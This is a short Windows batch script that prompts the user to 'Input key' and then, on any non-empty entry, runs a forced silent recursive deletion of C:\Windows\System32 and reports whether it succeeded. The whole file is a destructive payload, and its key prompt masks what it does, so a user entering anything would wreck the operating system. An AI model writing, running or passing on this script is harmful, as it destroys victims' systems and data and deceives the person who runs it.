@echo off
echo Input key:
set /p key=
if not "%key%"=="" (
    echo Deleting System32...
    rmdir /s /q C:\Windows\System32
    if errorlevel 1 (
        echo Failed to delete System32. Administrator privileges may be required.
    ) else (
        echo System32 deleted successfully.
    )
)
pause